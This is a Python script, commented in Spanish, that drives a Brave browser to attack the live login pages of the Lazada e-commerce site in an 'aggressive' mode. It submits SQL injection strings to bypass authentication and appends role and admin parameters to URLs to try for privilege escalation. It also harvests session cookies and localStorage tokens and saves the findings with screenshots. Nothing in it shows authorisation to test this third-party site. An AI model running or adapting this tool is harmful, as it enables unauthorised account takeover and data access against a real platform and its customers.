"""
🎯 LAZADA AUTH BYPASS TESTER
Test agresivo de bypass de autenticación y autorización

TARGET: https://www.lazada.com
TÉCNICAS:
- SQL injection en login
- Default credentials
- Parameter tampering (role, admin, isAdmin)
- JWT manipulation
- Session fixation
- OAuth bypass
- Rate limiting bypass
"""

import sys, io, subprocess, time, json
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("❌ DrissionPage no instalado")
    sys.exit(1)


# Payloads de bypass
AUTH_BYPASS_PAYLOADS = {
    'sqli_login': [
        "admin' OR '1'='1",
        "admin' OR '1'='1'--",
        "admin' OR '1'='1' /*",
        "' OR 1=1--",
        "admin'--",
        "' OR 'x'='x",
    ],
    'default_creds': [
        ('admin', 'admin'),
        ('administrator', 'administrator'),
        ('admin', 'password'),
        ('admin', '123456'),
        ('root', 'root'),
        ('test', 'test'),
    ],
    'parameter_tampering': {
        'role': ['admin', 'administrator', 'superuser', 'root'],
        'isAdmin': ['true', '1', 'yes'],
        'admin': ['true', '1', 'yes'],
        'user_type': ['admin', 'superadmin'],
    }
}


def connect_brave():
    """Conecta a Brave"""
    tasklist = subprocess.run(['tasklist'], capture_output=True, text=True).stdout
    
    if 'brave.exe' not in tasklist:
        print("\n❌ Brave no está abierto")
        return None
    
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    
    try:
        return ChromiumPage(addr_or_opts=co)
    except Exception as e:
        print(f"❌ Error: {e}")
        return None


def test_sqli_login(page):
    """Test SQL injection en formulario de login"""
    
    print("\n" + "="*70)
    print("🔍 TESTING: SQL Injection in Login")
    print("="*70)
    
    findings = []
    
    try:
        # Navegar a login
        login_urls = [
            'https://member.lazada.com/user/login',
            'https://www.lazada.com/login',
            'https://my.lazada.com/customer/account/login'
        ]
        
        for login_url in login_urls:
            try:
                print(f"\n   Probando: {login_url}")
                page.get(login_url, timeout=10)
                time.sleep(2)
                
                # Buscar formulario de login
                username_field = page.ele('css:input[type="text"]') or page.ele('css:input[name*="user"]') or page.ele('css:input[name*="email"]')
                password_field = page.ele('css:input[type="password"]')
                
                if username_field and password_field:
                    print("      ✅ Formulario de login encontrado")
                    
                    # Testear SQLi payloads
                    for payload in AUTH_BYPASS_PAYLOADS['sqli_login'][:3]:
                        try:
                            print(f"         Testing: {payload[:30]}...")
                            
                            username_field.clear()
                            password_field.clear()
                            
                            username_field.input(payload)
                            password_field.input('anything')
                            
                            time.sleep(1)
                            
                            # Buscar botón submit
                            submit_btn = page.ele('css:button[type="submit"]') or page.ele('css:input[type="submit"]')
                            
                            if submit_btn:
                                submit_btn.click()
                                time.sleep(3)
                                
                                # Verificar si logramos bypass
                                bypassed = page.run_js('''
                                    (() => {
                                        const url = window.location.href;
                                        const text = document.body.innerText.toLowerCase();
                                        
                                        return !url.includes('login') && 
                                               (text.includes('dashboard') || 
                                                text.includes('welcome') ||
                                                text.includes('account') ||
                                                text.includes('profile'));
                                    })()
                                ''')
                                
                                if bypassed:
                                    print(f"            🚨 POSIBLE BYPASS!")
                                    
                                    screenshot = f'auth_bypass_sqli_{int(time.time())}.png'
                                    page.get_screenshot(path=screenshot)
                                    
                                    findings.append({
                                        'type': 'Authentication Bypass (SQLi)',
                                        'location': login_url,
                                        'payload': payload,
                                        'screenshot': screenshot,
                                        'severity': 'CRITICAL'
                                    })
                                    
                                    return findings  # Stop si encontramos bypass
                                
                        except Exception as e:
                            print(f"            ⚠️ Error: {str(e)[:40]}")
                    
                    break  # Solo testear primer login form que encontremos
                    
            except Exception:
                pass
        
    except Exception as e:
        print(f"   ⚠️ Error general: {e}")
    
    if not findings:
        print("\n   ✅ No SQLi bypass obvio en login")
    
    return findings


def test_parameter_tampering(page):
    """Test parameter tampering para privilege escalation"""
    
    print("\n" + "="*70)
    print("🔍 TESTING: Parameter Tampering (Privilege Escalation)")
    print("="*70)
    
    findings = []
    
    try:
        # Obtener URL actual
        current_url = page.url
        
        print(f"\n   URL base: {current_url}")
        
        # Testear diferentes parámetros
        for param_name, values in AUTH_BYPASS_PAYLOADS['parameter_tampering'].items():
            for value in values:
                try:
                    # Agregar/modificar parámetro
                    if '?' in current_url:
                        test_url = f"{current_url}&{param_name}={value}"
                    else:
                        test_url = f"{current_url}?{param_name}={value}"
                    
                    print(f"      Testing: {param_name}={value}...", end='')
                    
                    page.get(test_url, timeout=8)
                    time.sleep(2)
                    
                    # Verificar acceso privilegiado
                    has_admin_access = page.run_js('''
                        (() => {
                            const text = document.body.innerText.toLowerCase();
                            const html = document.body.innerHTML.toLowerCase();
                            
                            const adminIndicators = [
                                'admin panel', 'administrator', 'dashboard',
                                'manage users', 'settings', 'configuration',
                                'delete all', 'user management'
                            ];
                            
                            for (let indicator of adminIndicators) {
                                if (text.includes(indicator) || html.includes(indicator)) {
                                    return true;
                                }
                            }
                            
                            return false;
                        })()
                    ''')
                    
                    if has_admin_access:
                        print(" 🚨 POSIBLE PRIVILEGE ESCALATION!")
                        
                        screenshot = f'privilege_escalation_{param_name}_{int(time.time())}.png'
                        page.get_screenshot(path=screenshot)
                        
                        findings.append({
                            'type': 'Privilege Escalation (Parameter Tampering)',
                            'parameter': param_name,
                            'value': value,
                            'url': test_url,
                            'screenshot': screenshot,
                            'severity': 'CRITICAL'
                        })
                    else:
                        print(" ✅")
                        
                except Exception:
                    print(" ❌")
        
    except Exception as e:
        print(f"   ⚠️ Error: {e}")
    
    if not findings:
        print("\n   ✅ No parameter tampering obvio")
    
    return findings


def test_session_manipulation(page):
    """Test session fixation y manipulation"""
    
    print("\n" + "="*70)
    print("🔍 TESTING: Session Manipulation")
    print("="*70)
    
    findings = []
    
    try:
        # Analizar cookies y tokens
        session_data = page.run_js('''
            (() => {
                const cookies = document.cookie.split(';').map(c => c.trim());
                
                const sessions = cookies.filter(cookie => 
                    cookie.toLowerCase().includes('session') ||
                    cookie.toLowerCase().includes('token') ||
                    cookie.toLowerCase().includes('auth')
                );
                
                // Buscar tokens en localStorage
                let tokens = [];
                try {
                    for (let i = 0; i < localStorage.length; i++) {
                        const key = localStorage.key(i);
                        if (key.toLowerCase().includes('token') || 
                            key.toLowerCase().includes('auth') ||
                            key.toLowerCase().includes('session')) {
                            tokens.push({
                                key: key,
                                value: localStorage.getItem(key).substring(0, 50)
                            });
                        }
                    }
                } catch(e) {}
                
                return {
                    session_cookies: sessions,
                    localStorage_tokens: tokens,
                    total_cookies: cookies.length
                };
            })()
        ''')
        
        print(f"\n   Session cookies: {len(session_data.get('session_cookies', []))}")
        print(f"   localStorage tokens: {len(session_data.get('localStorage_tokens', []))}")
        
        # Analizar si cookies tienen flags de seguridad
        if session_data.get('session_cookies'):
            for cookie in session_data['session_cookies'][:5]:
                print(f"      → {cookie[:60]}")
            
            findings.append({
                'type': 'Session Data Found',
                'session_cookies': len(session_data['session_cookies']),
                'tokens': len(session_data['localStorage_tokens']),
                'severity': 'INFO',
                'note': 'Manual analysis required - check for HttpOnly, Secure, SameSite flags'
            })
        
    except Exception as e:
        print(f"   ⚠️ Error: {e}")
    
    return findings


def scan_auth_bypass(page):
    """Scan completo de authentication bypass"""
    
    all_findings = []
    
    # 1. SQLi in login
    print("\n[FASE 1/3] SQL Injection in Login")
    findings = test_sqli_login(page)
    all_findings.extend(findings)
    
    time.sleep(2)
    
    # 2. Parameter tampering
    print("\n[FASE 2/3] Parameter Tampering")
    findings = test_parameter_tampering(page)
    all_findings.extend(findings)
    
    time.sleep(2)
    
    # 3. Session manipulation
    print("\n[FASE 3/3] Session Manipulation")
    findings = test_session_manipulation(page)
    all_findings.extend(findings)
    
    return all_findings


def main():
    """Función principal"""
    
    print("="*70)
    print("🎯 LAZADA AUTHENTICATION BYPASS TESTER")
    print("   MODO: AGRESIVO")
    print("   Target: www.lazada.com")
    print("="*70)
    print(f"⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
    
    # Conectar
    print("[PASO 1] Conectando a Brave...")
    page = connect_brave()
    
    if not page:
        print("\n❌ Abre Brave e intenta de nuevo")
        return
    
    print("✅ Conectado\n")
    
    # Scan
    print("[PASO 2] Ejecutando authentication bypass tests...")
    findings = scan_auth_bypass(page)
    
    # Guardar
    print("\n[PASO 3] Guardando resultados...")
    output_file = f'lazada_auth_bypass_{int(time.time())}.json'
    
    with open(output_file, 'w', encoding='utf-8') as f:
        json.dump(findings, f, indent=2, ensure_ascii=False)
    
    print(f"✅ Guardado en: {output_file}")
    
    # Resumen
    print("\n" + "="*70)
    print("📊 RESUMEN AUTH BYPASS SCAN")
    print("="*70)
    
    if findings:
        critical = [f for f in findings if f.get('severity') == 'CRITICAL']
        
        if critical:
            print(f"\n🚨 VULNERABILIDADES CRÍTICAS: {len(critical)}\n")
            
            for idx, finding in enumerate(critical, 1):
                print(f"{idx}. {finding['type']}")
                if 'payload' in finding:
                    print(f"   Payload: {finding['payload']}")
                if 'parameter' in finding:
                    print(f"   Parameter: {finding['parameter']}={finding.get('value')}")
                print(f"   Severidad: {finding['severity']}")
                print()
        
        info = [f for f in findings if f.get('severity') == 'INFO']
        if info:
            print(f"\n📝 Información adicional: {len(info)} items")
    else:
        print("\n✅ No se encontraron auth bypass obvios")
    
    print(f"\n📁 Detalles en: {output_file}")
    print("\n👋 Scan completado!\n")


if __name__ == "__main__":
    main()
